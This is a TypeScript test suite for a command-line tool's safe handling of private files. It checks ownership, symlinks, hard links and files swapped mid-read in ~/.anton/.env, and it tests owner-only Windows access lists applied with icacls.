      expect(readOwnTextFileSync(antonEnv, { ...LINUX, inAntonHome: true })).toBeNull();
      expect(warnings(ROOTS_LEFTOVER)).toHaveLength(1);
    });

    /* A sudo run that ran `ln -s` leaves root's link at ~/.anton/.env. */
    it.each([
      ['root’s 0644 file', () => {
        const rootsFile = write(path.join(root, 'roots.env'), 0o644, 'ANTON_DEPLOYMENT_ENV=custom\n');
        control.ownedByRoot.add(rootsFile);
        return rootsFile;
      }],
      ['the user’s own file', () => write(path.join(root, 'mine.env'), 0o600, 'ANTON_DEPLOYMENT_ENV=custom\n')],
    ])('reads root’s link to %s, and the analytics reader takes its names', (_case, make) => {
      fs.symlinkSync(make(), antonEnv);
      control.ownedByRoot.add(antonEnv);

      expect(readOwnTextFileSync(antonEnv, { ...LINUX, inAntonHome: true })).toBe('ANTON_DEPLOYMENT_ENV=custom\n');
      expect(antonDotenvNames(path.join(root, 'cwd'), home)).toEqual(new Set(['ANTON_DEPLOYMENT_ENV']));
      expect([warnings(SKIPPED), warnings(ROOTS_LEFTOVER)]).toEqual([[], []]);
    });

    it.each([
      ['root’s file its group can write', () => {
        const rootsFile = write(path.join(root, 'elsewhere.env'), 0o664, 'ANTON_DEPLOYMENT_ENV=planted\n');
        control.ownedByRoot.add(rootsFile);
        return rootsFile;
      }],
      ['nothing', () => path.join(root, 'missing.env')],
    ])('passes over root’s link to %s, with the warning that gives the chown command', (_case, make) => {
      fs.symlinkSync(make(), antonEnv);
      control.ownedByRoot.add(antonEnv);

      expect(readOwnTextFileSync(antonEnv, { ...LINUX, inAntonHome: true })).toBeNull();
      expect(warnings(ROOTS_LEFTOVER).map(([, , , message, fields]) => [message, fields])).toEqual([
        ['[private-files] did not read an entry in ~/.anton that root or an administrator owns, as running anton with sudo can leave one, since you can’t read it or what it leads to, its group or others can write it, or it leads to no file. Ask an administrator to check this entry before replacing it', { entry: '.env' }],
      ]);
    });

    it('refuses root’s link to another account’s file, with a warning that gives the chown command and says to delete the link', () => {
      const theirs = write(path.join(root, 'theirs.env'), 0o644, 'ANTON_MINDS_URL=https://another-account.invalid\n');
      control.ownedByAnotherAccount.add(theirs);
      fs.symlinkSync(theirs, antonEnv);
      control.ownedByRoot.add(antonEnv);

      expect(readOwnTextFileSync(antonEnv, { ...LINUX, inAntonHome: true })).toBeNull();
      const refused = warnings(ROOTS_LINK_REFUSED);
      expect(refused).toHaveLength(1);
      expect(refused[0][3]).toContain('Ask an administrator to remove the link without following it');
      expect(refused[0][3]).not.toMatch(/Remove the link/);
    });

    it.each(EXPOSED_ON_THE_WAY)('refuses root’s link that leads to %s, with the warning that says to delete the link', (_case, make) => {
      fs.symlinkSync(make(), antonEnv);
      control.ownedByRoot.add(antonEnv);

      expect(readOwnTextFileSync(antonEnv, { ...LINUX, inAntonHome: true })).toBeNull();
      expect(warnings(ROOTS_LINK_REFUSED)).toHaveLength(1);
      expect(warnings(ROOTS_LEFTOVER)).toEqual([]);
    });

    /* The reader that must answer at once resolves root's link step for step
     * as the home pass does (`resolveRootsLinkSync`). */
    describe('root’s link, by the resolution a reader that must answer at once makes', () => {
      const IN_ANTON_HOME = { ...LINUX, inAntonHome: true };
      const CUSTOM = 'ANTON_DEPLOYMENT_ENV=custom\n';
      let rootsFile: string;
      beforeEach(() => {
        rootsFile = write(path.join(home, 'roots.env'), 0o644, CUSTOM);
        control.ownedByRoot.add(rootsFile);
      });
      const rootsLink = (entry: string, target: string) => {
        fs.symlinkSync(target, entry);
        control.ownedByRoot.add(entry);
        return entry;
      };

      it('reads root’s link through a chain of root’s links to root’s 0644 file', () => {
        rootsLink(antonEnv, rootsLink(path.join(root, 'middle.env'), rootsFile));

        expect(readOwnTextFileSync(antonEnv, IN_ANTON_HOME)).toBe(CUSTOM);
      });

      it('reads root’s relative link that climbs out of ~/.anton with .. to root’s 0644 file', () => {
        rootsLink(antonEnv, path.join('..', 'roots.env'));

        expect(readOwnTextFileSync(antonEnv, IN_ANTON_HOME)).toBe(CUSTOM);
      });

      it('passes over root’s link to root’s 0644 pipe, which is neither a file nor a folder, with the chown warning', () => {
        rootsLink(antonEnv, rootsPipe(path.join(root, 'pipe')));

        expect(readOwnTextFileSync(antonEnv, IN_ANTON_HOME)).toBeNull();
        expect(warnings(ROOTS_LEFTOVER)).toHaveLength(1);
      });

      /* The mode bits miss an access list, such as macOS's deny entry. */
      it('passes over root’s link to root’s file whose bits let the user read it but whose access the kernel denies', () => {
        rootsLink(antonEnv, rootsFile);
        control.accessSyncDenied.add(rootsFile);

        expect(readOwnTextFileSync(antonEnv, IN_ANTON_HOME)).toBeNull();
        expect(warnings(ROOTS_LEFTOVER)).toHaveLength(1);
      });

      it('throws ChangedWhileChecked, reading nothing, when what root’s link leads to is swapped once the reader has opened it', () => {
        rootsLink(antonEnv, rootsFile);
        control.onOpenSync = (entry, phase) => {
          if (entry !== antonEnv || phase !== 'after') return;
          control.onOpenSync = null;
          fs.renameSync(write(`${rootsFile}.swapped`, 0o644, 'ANTON_DEPLOYMENT_ENV=swapped\n'), rootsFile);
        };

        expect(() => readOwnTextFileSync(antonEnv, IN_ANTON_HOME)).toThrow(ChangedWhileChecked);
      });

      /* An administrator can already act as root. */
      it('reads an administrator’s link to root’s 0644 file, by the account directory getent lists', () => {
        linuxAccounts({ admins: [{ name: 'ops', uid: process.getuid!() + 1 }] });
        fs.symlinkSync(rootsFile, antonEnv);
        control.linkOfAnotherAccount.add(antonEnv);

        expect(readOwnTextFileSync(antonEnv, IN_ANTON_HOME)).toBe(CUSTOM);
      });

      it('reads an administrator’s link to root’s 0644 file on macOS, by the account directory dscl lists', () => {
        const user = os.userInfo().username;
        const ops = process.getuid!() + 1;
        const answers: Record<string, string> = {
          '/Groups PrimaryGroupID': `own ${process.getgid!()}\nadmin 80\n`,
          '/Groups GroupMembership': 'admin root ops\n',
          '/Groups NestedGroups': '',
          '/Users PrimaryGroupID': `${user} ${process.getgid!()}\nops 80\nroot 0\n`,
          '/Users UniqueID': `${user} ${process.getuid!()}\nops ${ops}\nroot 0\n`,
          '/ SearchPath': 'SearchPath: /Local/Default\n',
        };
        execFile.mockImplementation((cmd: string, args: string[], _opts: unknown, cb: (err: Error | null, stdout?: string) => void) => {
          const answer = cmd === '/usr/bin/dscl' ? answers[`${args[2]} ${args[3]}`] : undefined;
          return answer === undefined ? cb(new Error(`not found: ${cmd}`)) : cb(null, answer);
        });
        fs.symlinkSync(rootsFile, antonEnv);
        control.linkOfAnotherAccount.add(antonEnv);

        expect(readOwnTextFileSync(antonEnv, { platform: 'darwin', inAntonHome: true })).toBe(CUSTOM);
      });

      it('resolves root’s relative link from the folder the kernel reaches ~/.anton at, through a link whose text climbs with ..', () => {
        const reached = rootsLinkBesideAntonReachedThroughDotDot();

        expect(readOwnTextFileSync(reached.env, IN_ANTON_HOME)).toBe('ANTON_MINDS_URL=prod');
      });
    });
  });
});

describe('readOwnFile', () => {
  it('reads a regular file the user owns', async () => {
    const file = write(path.join(root, '.anton', '.env'), 0o644, 'ANTON_MINDS_URL=prod');

    expect(await readOwnFile(file, LINUX)).toEqual({ kind: 'read', data: Buffer.from('ANTON_MINDS_URL=prod') });
  });

  it('reports no file at a name that holds none', async () => {
    expect(await readOwnFile(path.join(root, 'absent.env'), LINUX)).toEqual({ kind: 'absent' });
  });

  it('refuses a file another account owns, by the descriptor it would read', async () => {
    const file = write(path.join(root, '.anton', '.env'), 0o644, 'PLANTED_BY=another-account');
    control.ownedByAnotherAccount = new Set([file]);

    expect(await readOwnFile(file, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner' });
  });

  it('refuses a link, even to a file the user owns, and never reads through it', async () => {
    const target = write(path.join(root, 'real.env'), 0o600, 'ANTON_MINDS_URL=prod');
    const file = path.join(folder(path.join(root, '.anton'), 0o755), '.env');
    fs.symlinkSync(target, file);

    expect(await readOwnFile(file, LINUX)).toEqual({ kind: 'refused', refusal: 'link' });
  });

  it('throws for a folder of the user’s at the name, as a read of it would', async () => {
    const dir = folder(path.join(root, '.anton', '.env'), 0o755);

    await expect(readOwnFile(dir, LINUX)).rejects.toThrow(`${dir} is not a regular file`);
  });

  /* vfat, or CIFS mounted without uid=, reports one foreign owner for every
   * file, as readOwnTextFileSync and cowork-server's env_file_may_be_read
   * know. */
  it('reads a file on a filesystem that records no owner, where every file reports a foreign one', async () => {
    const file = write(path.join(root, '.anton', '.env'), 0o644, 'ANTON_MINDS_URL=prod');
    control.ownershipNotRecorded = true;

    expect(await readOwnFile(file, LINUX)).toEqual({ kind: 'read', data: Buffer.from('ANTON_MINDS_URL=prod') });
  });

  /* Running anton with sudo leaves files root owns in ~/.anton, and root can
   * already read every file, so in the user's own ~/.anton a file only root
   * can have made counts as the user's, as anton and cowork-server take it. */
  describe('with inAntonHome, for a file root owns in the user’s ~/.anton', () => {
    const IN_ANTON_HOME = { ...LINUX, inAntonHome: true };
    let anton: string;
    beforeEach(() => {
      anton = folder(path.join(root, '.anton'), 0o700);
    });

    it('reads root’s file with one name that the user can read', async () => {
      const file = write(path.join(anton, '.env'), 0o644, 'ANTON_MINDS_URL=prod');
      control.ownedByRoot = new Set([file]);

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'read', data: Buffer.from('ANTON_MINDS_URL=prod') });
      // Anywhere else, root's file is another account's.
      expect(await readOwnFile(file, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner' });
    });

    /* The file is the test's own, so the user can open a 0640 one: only its
     * modes, read as root's with the user outside its group, say no. A 0000
     * one the kernel refuses to open. */
    it.each([
      ['its modes keep the user out', 0o640],
      ['the kernel keeps the user out', 0o000],
    ])('reports root’s file with one name as roots-unreadable, reading nothing, when %s', async (_case, mode) => {
      const file = write(path.join(anton, '.env'), mode, 'ANTON_MINDS_API_KEY=secret');
      control.ownedByRoot = new Set([file]);
      vi.spyOn(process, 'getgid').mockReturnValue(-1);
      vi.spyOn(process, 'getgroups').mockReturnValue([]);

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'roots-unreadable' });
    });

    /* On macOS any account can give root's file another name in a folder it
     * can write, as an older build left ~/.anton. One others can write is no
     * hard link only the user can have made, even where Linux protects them. */
    it('refuses root’s file with a second name', async () => {
      const file = write(path.join(anton, '.env'), 0o664, 'PLANTED_BY=another-account');
      fs.linkSync(file, path.join(root, 'second-name'));
      control.ownedByRoot = new Set([file]);

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'refused', refusal: 'another-owner' });
    });

    it('refuses root’s file in a folder another account owns', async () => {
      const file = write(path.join(anton, '.env'), 0o644, 'PLANTED_BY=another-account');
      control.ownedByRoot = new Set([file]);
      control.ownedByAnotherAccount = new Set([anton]);

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'refused', refusal: 'another-owner' });
    });

    it('refuses a file another account owns, as without inAntonHome', async () => {
      const file = write(path.join(anton, '.env'), 0o644, 'PLANTED_BY=another-account');
      control.ownedByAnotherAccount = new Set([file]);

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'refused', refusal: 'another-owner' });
    });

    /* `sudo` makes files 0644 or 0600; another account may have written one
     * its group or others can write. */
    it.each([
      ['others', 0o666],
      ['its group', 0o664],
    ])('reports root’s file with one name that %s can write as roots-unreadable, reading nothing', async (_case, mode) => {
      const file = write(path.join(anton, '.env'), mode, 'ANTON_MINDS_URL=https://another-account.invalid');
      control.ownedByRoot = new Set([file]);

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'roots-unreadable' });
    });

    it.each([
      ['root’s 0644 file', () => {
        const rootsFile = write(path.join(root, 'roots.env'), 0o644, 'ANTON_MINDS_URL=prod');
        control.ownedByRoot.add(rootsFile);
        return rootsFile;
      }],
      ['the user’s own file', () => write(path.join(root, 'mine.env'), 0o600, 'ANTON_MINDS_URL=prod')],
    ])('reads root’s one-name link to %s', async (_case, make) => {
      const file = path.join(anton, '.env');
      fs.symlinkSync(make(), file);
      control.ownedByRoot.add(file);

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'read', data: Buffer.from('ANTON_MINDS_URL=prod') });
      // Anywhere else, a link is refused.
      expect(await readOwnFile(file, LINUX)).toEqual({ kind: 'refused', refusal: 'link' });
    });

    it('reports root’s link to a target behind a folder the user can’t search as roots-unreadable', async () => {
      const locked = folder(path.join(root, 'locked'), 0o755);
      const target = write(path.join(locked, 'roots.env'), 0o644, 'ANTON_MINDS_URL=prod');
      control.ownedByRoot.add(target);
      fs.chmodSync(locked, 0o000);
      const file = path.join(anton, '.env');
      fs.symlinkSync(target, file);
      control.ownedByRoot.add(file);
      try {
        expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'roots-unreadable' });
      } finally {
        fs.chmodSync(locked, 0o755);
      }
    });

    it('refuses root’s link to another account’s file, with a warning that gives the chown command and says to delete the link', async () => {
      const theirs = write(path.join(root, 'theirs.env'), 0o644, 'PLANTED_BY=another-account');
      control.ownedByAnotherAccount.add(theirs);
      const file = path.join(anton, '.env');
      fs.symlinkSync(theirs, file);
      control.ownedByRoot.add(file);

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'refused', refusal: 'another-owner' });
      expect(warnings(ROOTS_LINK_REFUSED)[0][3]).toContain('Ask an administrator to remove the link without following it');
    });

    it.each(EXPOSED_ON_THE_WAY)('refuses root’s one-name link that leads to %s, with the warning that says to delete the link', async (_case, make) => {
      const file = path.join(anton, '.env');
      fs.symlinkSync(make(), file);
      control.ownedByRoot.add(file);

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'refused', refusal: 'another-owner' });
      expect(warnings(ROOTS_LINK_REFUSED)).toHaveLength(1);
      expect(warnings(ROOTS_LEFTOVER)).toEqual([]);
    });

    it('reports root’s link to root’s 0644 pipe, which is neither a file nor a folder, as roots-unreadable', async () => {
      const file = path.join(anton, '.env');
      fs.symlinkSync(rootsPipe(path.join(root, 'pipe')), file);
      control.ownedByRoot.add(file);

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'roots-unreadable' });
    });

    it('reports root’s link to root’s file whose bits let the user read it but whose access the kernel denies as roots-unreadable', async () => {
      const rootsFile = write(path.join(root, 'roots.env'), 0o644, 'ANTON_MINDS_URL=prod');
      control.ownedByRoot.add(rootsFile);
      const file = path.join(anton, '.env');
      fs.symlinkSync(rootsFile, file);
      control.ownedByRoot.add(file);
      const access = fs.promises.access;
      vi.spyOn(fs.promises, 'access').mockImplementation(async (entry, mode) => {
        if (String(entry) === rootsFile) throw Object.assign(new Error('EACCES: permission denied, access'), { code: 'EACCES' });
        return access(entry, mode);
      });

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'roots-unreadable' });
    });

    it('throws ChangedWhileChecked, reading nothing, when what root’s link leads to is swapped between its resolution and the open', async () => {
      const rootsFile = write(path.join(root, 'roots.env'), 0o644, 'ANTON_MINDS_URL=prod');
      control.ownedByRoot.add(rootsFile);
      const file = path.join(anton, '.env');
      fs.symlinkSync(rootsFile, file);
      control.ownedByRoot.add(file);
      // The first open of the name is the no-follow one, which finds the link; the second follows it.
      let opens = 0;
      control.onOpenSync = (entry, phase) => {
        if (entry !== file || phase !== 'before' || ++opens < 2) return;
        control.onOpenSync = null;
        fs.renameSync(write(`${rootsFile}.swapped`, 0o644, 'ANTON_MINDS_URL=https://another-account.invalid'), rootsFile);
      };

      await expect(readOwnFile(file, IN_ANTON_HOME)).rejects.toThrow(ChangedWhileChecked);
    });

    /* Root's file was there when the resolution kept the link, so a link
     * that leads nowhere at the open changed while it was checked, and the
     * import skips it, with no chown warning for a file that is gone. */
    it('throws ChangedWhileChecked, reading nothing, when what root’s link leads to is gone between its resolution and the open', async () => {
      const rootsFile = write(path.join(root, 'roots.env'), 0o644, 'ANTON_MINDS_URL=prod');
      control.ownedByRoot.add(rootsFile);
      const file = path.join(anton, '.env');
      fs.symlinkSync(rootsFile, file);
      control.ownedByRoot.add(file);
      // The first open of the name is the no-follow one, which finds the link; the second follows it.
      let opens = 0;
      control.onOpenSync = (entry, phase) => {
        if (entry !== file || phase !== 'before' || ++opens < 2) return;
        control.onOpenSync = null;
        fs.rmSync(rootsFile);
      };

      await expect(readOwnFile(file, IN_ANTON_HOME)).rejects.toThrow(ChangedWhileChecked);
      expect(warnings('private_files_did_not_read_a_leftover_root_owns_in_the_legacy_home')).toEqual([]);
    });

    /* The import wants a file: a link that leads to a folder, or one the
     * kernel can't follow to the end, is left out, and the import goes on. */
    it('refuses root’s link to root’s 0755 folder as a link, reading nothing', async () => {
      const rootsFolder = folder(path.join(root, 'lib'), 0o755);
      control.ownedByRoot.add(rootsFolder);
      const file = path.join(anton, '.env');
      fs.symlinkSync(rootsFolder, file);
      control.ownedByRoot.add(file);

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'refused', refusal: 'link' });
    });

    /* macOS's kernel follows 32 links, where the resolution follows 40. */
    it('reports root’s link the resolution kept as roots-unreadable when the kernel won’t follow that many links', async () => {
      const rootsFile = write(path.join(root, 'roots.env'), 0o644, 'ANTON_MINDS_URL=prod');
      control.ownedByRoot.add(rootsFile);
      const file = path.join(anton, '.env');
      fs.symlinkSync(rootsFile, file);
      control.ownedByRoot.add(file);
      // The first open of the name is the no-follow one, which finds the link; the second follows it.
      let opens = 0;
      control.onOpenSync = (entry, phase) => {
        if (entry === file && phase === 'before' && ++opens === 2) throw Object.assign(new Error(`ELOOP: too many symbolic links encountered, open '${file}'`), { code: 'ELOOP' });
      };

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'roots-unreadable' });
    });

    it.each([
      ['nothing, as absent', () => path.join(root, 'moved.env'), null, { kind: 'absent' }],
      ['a folder of the user’s, as a link', () => folder(path.join(root, 'dotfiles'), 0o700), null, { kind: 'refused', refusal: 'link' }],
      ['a file the kernel keeps the user out of, as a link', () => write(path.join(root, 'locked.env'), 0o600), 'EACCES', { kind: 'refused', refusal: 'link' }],
    ] as const)('takes the user’s own one-name link to %s, rather than throw', async (_case, make, openFails, taken) => {
      const file = path.join(anton, '.env');
      fs.symlinkSync(make(), file);
      let opens = 0;
      control.onOpenSync = (entry, phase) => {
        if (openFails !== null && entry === file && phase === 'before' && ++opens === 2) throw Object.assign(new Error(`${openFails}: forced by test, open '${file}'`), { code: openFails });
      };

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual(taken);
    });

    /* The kernel takes a `..` in a link's text after the link before it, as
     * Node's JS realpath does not: it folds `l/..` away first. */
    it('resolves root’s relative link from the folder the kernel reaches ~/.anton at, through a link whose text climbs with ..', async () => {
      const reached = rootsLinkBesideAntonReachedThroughDotDot();

      expect(await readOwnFile(reached.env, IN_ANTON_HOME)).toEqual({ kind: 'read', data: Buffer.from('ANTON_MINDS_URL=prod') });
    });

    /* anton and cowork-server read the user's own link there. */
    it('reads the user’s own one-name link to the user’s own file, and refuses one to another account’s file', async () => {
      const file = path.join(anton, '.env');
      const mine = write(path.join(root, 'mine.env'), 0o600, 'ANTON_MINDS_URL=prod');
      fs.symlinkSync(mine, file);

      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'read', data: Buffer.from('ANTON_MINDS_URL=prod') });

      control.targetOfAnotherAccount.add(file);
      expect(await readOwnFile(file, IN_ANTON_HOME)).toEqual({ kind: 'refused', refusal: 'another-owner' });
    });
  });
});

describe('writePrivateFileSync', () => {
  it('renames a new 0600 file over the name, so a second name to the old file receives nothing', () => {
    const file = write(path.join(home, 'keychain-fallback.json'), 0o666, '{}');
    const theirs = path.join(folder(path.join(root, 'theirs'), 0o755), 'kf.json');
    fs.linkSync(file, theirs);

    writePrivateFileSync(file, '{"secret":"value"}');

    expect(fs.readFileSync(file, 'utf8')).toBe('{"secret":"value"}');
    expect(modeOf(file)).toBe(0o600);
    expect(fs.lstatSync(file).nlink).toBe(1);
    expect(fs.readFileSync(theirs, 'utf8')).toBe('{}');
    expect(fs.readdirSync(home)).toEqual(['keychain-fallback.json']);
  });

  it('leaves no temp file when the rename fails', () => {
    const file = write(path.join(home, 'state.json'), 0o600, '{}');
    Object.assign(control, { renameFailCode: 'EIO', renameFailTimes: 1 });

    expect(() => writePrivateFileSync(file, '{"a":1}')).toThrow(/EIO/);

    expect(fs.readdirSync(home)).toEqual(['state.json']);
    expect(fs.readFileSync(file, 'utf8')).toBe('{}');
  });
});

/* Code mode's refusal names what holds `.claude-mindshub`'s name. */
describe('pinPrivateDir, where a project folder’s name holds no folder', () => {
  it('refuses a file there as not a folder', () => {
    const dir = write(path.join(root, 'repo', '.claude-mindshub'), 0o644);

    expect(() => pinPrivateDir(dir, { ...LINUX, allowHomeLink: false })).toThrow(new PrivateFolderError('not-a-folder', dir));
  });

  it.each([
    ['nothing', (target: string) => target],
    ['a file', (target: string) => write(target, 0o644)],
  ])('refuses a link to %s there as a link', (_case, arrange) => {
    const dir = path.join(folder(path.join(root, 'repo'), 0o755), '.claude-mindshub');
    fs.symlinkSync(arrange(path.join(root, 'target')), dir);

    expect(() => pinPrivateDir(dir, { ...LINUX, allowHomeLink: false })).toThrow(new PrivateFolderError('link', dir));
  });
});

describe('restrictToOwnerOnWindows', () => {
  const USER = 'S-1-5-21-1-2-3-1001';
  /* This computer's account domain, which the fakes report for its own accounts. */
  const MACHINE_DOMAIN = 'S-1-5-21-1-2-3';
  const ANOTHER_ACCOUNT = 'S-1-5-21-9-9-9-1002';
  const OWNER_ONLY = `D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`;
  /* The list a folder under C:\ inherits: Authenticated Users may change it, and Users read it. */
  const INHERITED = 'D:AI(A;OICIID;FA;;;SY)(A;OICIID;FA;;;BA)(A;OICIID;0x1301bf;;;AU)(A;OICIID;0x1200a9;;;BU)';
  const LISTED = { ownershipRecorded: true, closedThisRun: true, ownersAfterList: new Map() };
  const USED_AS_IT_IS = { ownershipRecorded: false, closedThisRun: false, ownersAfterList: new Map() };

  type Tools = {
    user?: string | null;
    owners?: Record<string, FakeOwner>;
    /* The owner of every probe file Cowork makes, the user's unless set. */
    probeOwner?: FakeOwner;
    ownerReadFails?: boolean;
    /* Every PowerShell run fails, as where AppLocker blocks PowerShell. */
    powershellBlocked?: boolean;
    /* Every PowerShell run ends at its time limit, as on a machine too busy
     * to answer in time, reported as execFileSync reports one. */
    powershellTimesOut?: boolean;
    powershellBusy?: boolean;
    /* The folder's list, which `icacls /save` writes, or null when the save
     * fails. A folder under C:\ inherits its list, so the first visit applies. */
    saved?: string | null;
    /* The list `icacls /save` writes for an entry, by its path, in place of
     * `saved`. */
    lists?: Record<string, string>;
    applyFails?: boolean;
    /* The entry, by its path, whose list a `/restore` fails to set. */
    restoreFailsFor?: string;
    /* The exit code that `/restore` fails with, as icacls exits with the
     * Windows error, 5 when Windows denies the change; none for a failure that
     * names no cause, as a run that times out. */
    restoreFailsWith?: number;
    nativeResult?: string | Error;
    languageMode?: string;
    volumeFileSystem?: string;
    keepsAccessLists?: boolean | null;
    duringApply?: () => void;
    /* What another account does while an owner read runs, before Get-Acl
     * reaches the paths. */
    duringOwnerRead?: (paths: string[]) => void;
    /* The owner of each junction or symbolic link itself, by its path, the
     * user's unless set: a SID, or `denied`. */
    linkOwners?: Record<string, string>;
    linkOwnerReadFails?: boolean;
    /* The link owner read's whole output for the links it asks about, in
     * place of one line per link. */
    linkOwnerReadOutput?: (links: string[]) => string;
  };

  let originalSystemRoot: string | undefined;
  let ownerReads: string[][];
  let linkOwnerReads: string[][];
  /* What each `icacls /restore` set, read from its file while it ran. */
  let restores: RestoredList[];
  beforeEach(() => {
    originalSystemRoot = process.env.SystemRoot;
    process.env.SystemRoot = 'C:\\Windows';
    ownerReads = [];
    linkOwnerReads = [];
    restores = [];
  });
  afterEach(() => {
    if (originalSystemRoot === undefined) delete process.env.SystemRoot;
    else process.env.SystemRoot = originalSystemRoot;
  });

  const isProbe = (entry: string) => path.basename(entry).startsWith('.cowork-owner-probe-');

  /* whoami answers with the user's SID, or with no SID when `user` is null.
   * PowerShell answers each owner read with Get-Acl's SDDL for every path (the
   * user's unless `owners` names another), the language-mode question with
   * `languageMode`, and the volume question with its access-list flag. `icacls
   * /save` writes the folder's name and list as UTF-16 SDDL, or fails; the
   * icacls apply, a `/restore` from the file Cowork wrote, answers as told, and
   * what it set is recorded in `restores`. The link owner read answers with each link's own owner,
   * the user's unless `linkOwners` names another. Only the full System32
   * paths answer. */
  function windowsTools({ user = USER, owners = {}, probeOwner = user ?? USER, ownerReadFails = false, powershellBlocked = false, powershellTimesOut = false, powershellBusy = false, saved = INHERITED, lists = {}, applyFails = false, restoreFailsFor, restoreFailsWith, nativeResult, languageMode = 'FullLanguage', volumeFileSystem, keepsAccessLists = null, duringApply, duringOwnerRead, linkOwners = {}, linkOwnerReadFails = false, linkOwnerReadOutput }: Tools = {}): void {
    const restoredForReadback = new Map<string, string>();
    execFile.mockImplementation((cmd: string, args: string[], opts: { env?: Record<string, string> }, cb: (err: Error | null, stdout?: string) => void) => {
      if (cmd === ICACLS && args.includes('/save')) {
        const list = restoredForReadback.get(args[0]) ?? lists[args[0]] ?? saved;
        restoredForReadback.delete(args[0]);
        if (list === null) return cb(new Error('no list'));
        writeSavedList(args, list);
        return cb(null);
      }
      if (cmd === ICACLS) {
        const restored = restoredList(args);
        if (restored !== undefined) restores.push(restored);
        duringApply?.();
        const failsHere = restored !== undefined && path.join(args[0], restored.name.replace(/^\ufeff/, '')) === restoreFailsFor;
        if (failsHere) return cb(Object.assign(new Error('icacls failed'), restoreFailsWith === undefined ? {} : { code: restoreFailsWith }));
        if (restored && !applyFails) restoredForReadback.set(path.join(args[0], restored.name.replace(/^\ufeff/, '')), restored.sddl);
        return cb(applyFails ? new Error('icacls failed') : null);
      }
      if (cmd === WHOAMI) return cb(null, user === null ? 'INFO: no user\r\n' : whoamiAnswer(user));
      if (cmd !== POWERSHELL) return cb(new Error(`not a System32 tool: ${cmd}`));
      if (powershellBlocked) return cb(Object.assign(new Error('This program is blocked by group policy.'), { code: 'EACCES' }));
      if (powershellBusy) return cb(Object.assign(new Error('PowerShell temporarily unavailable'), { code: 'EAGAIN' }));
      if (powershellTimesOut) return cb(Object.assign(new Error(`spawnSync ${POWERSHELL} ETIMEDOUT`), { code: 'ETIMEDOUT', signal: 'SIGTERM' }));
      const links = linkOwnerReadPaths(opts.env);
      if (links !== undefined) {
        linkOwnerReads.push(links);
        if (linkOwnerReadFails) return cb(new Error('powershell failed'));
        if (linkOwnerReadOutput !== undefined) return cb(null, linkOwnerReadOutput(links));
        return cb(null, linkOwnerReadAnswer(links, (entry) => linkOwners[entry] ?? USER));
      }
      const paths = ownerReadPaths(opts.env);
      if (paths !== undefined) {
        ownerReads.push(paths);
        if (ownerReadFails) return cb(new Error('powershell failed'));
        duringOwnerRead?.(paths);
        return cb(null, ownerReadAnswer(paths, (entry) => owners[entry] ?? (isProbe(entry) ? probeOwner : USER)));
      }
      if (powershellScript(args).includes('Win32_UserAccount')) return cb(null, `${MACHINE_DOMAIN}\r\n`);
      if (opts.env?.COWORK_ACL_ENTRY) {
        if (nativeResult instanceof Error) return cb(nativeResult);
        const actual = nativeResult ?? opts.env.COWORK_ACL_LIST;
        restoredForReadback.set(opts.env.COWORK_ACL_ENTRY, actual);
        return cb(null, actual);
      }
      if (opts.env?.COWORK_PRIVATE_DIR === undefined) return cb(null, `${languageMode}\r\n`);
      if (volumeFileSystem !== undefined) return cb(null, `${volumeFileSystem}\r\n`);
      if (keepsAccessLists === null) return cb(new Error('powershell failed'));
      return cb(null, keepsAccessLists ? 'True\r\n' : 'False\r\n');
    });
  }

  /* Runs `body` while process.platform reads win32, with the profile at
   * `profile` and the temp folder at `temp`, for the choices Cowork makes only
   * on Windows: where its tools' files go, and how it holds a probe. */
  async function asWindowsProcess<T>({ profile, temp }: { profile: string; temp: string }, body: () => Promise<T>): Promise<T> {
    const before = { HOME: process.env.HOME, TMPDIR: process.env.TMPDIR, platform: Object.getOwnPropertyDescriptor(process, 'platform')! };
    process.env.HOME = profile;
    process.env.TMPDIR = temp;
    Object.defineProperty(process, 'platform', { value: 'win32' });
    try {
      return await body();
    } finally {
      Object.defineProperty(process, 'platform', before.platform);
      for (const key of ['HOME', 'TMPDIR'] as const) {
        if (before[key] === undefined) delete process.env[key];
        else process.env[key] = before[key];
      }
    }
  }

  const applies = () => execFile.mock.calls.filter(([cmd, args]) => cmd === ICACLS && (args as string[]).includes('/restore'));
  const volumeQuestions = () => execFile.mock.calls.filter(([cmd, , opts]) => cmd === POWERSHELL && (opts as { env: Record<string, string> }).env.COWORK_PRIVATE_DIR !== undefined);
  const mindshub = () => folder(path.join(root, 'repo', '.claude-mindshub'), 0o755);
  const refusalOf = async (run: Promise<unknown>) => {
    try {
      await run;
    } catch (err) {
      return err;
    }
    return null;
  };

  it('replaces the folder’s list whole with SYSTEM, Administrators and the user, without OWNER RIGHTS, in one call, by the tools’ full System32 paths', async () => {
    const dir = mindshub();
    windowsTools();

    expect(await restrictToOwnerOnWindows(dir, WINDOWS)).toEqual(LISTED);

    expect(applies()).toEqual([[ICACLS, [path.dirname(dir), '/restore', expect.any(String), '/L', '/Q'], expect.anything(), expect.any(Function)]]);
    expect(restores).toEqual([{ name: `\ufeff${path.basename(dir)}`, sddl: OWNER_ONLY }]);
    expect(execFile.mock.calls.map(([cmd]) => cmd)).toEqual([WHOAMI, POWERSHELL, ICACLS, ICACLS]);
    expect(execFile.mock.calls[2][1]).toEqual([dir, '/save', expect.any(String), '/L', '/Q']);
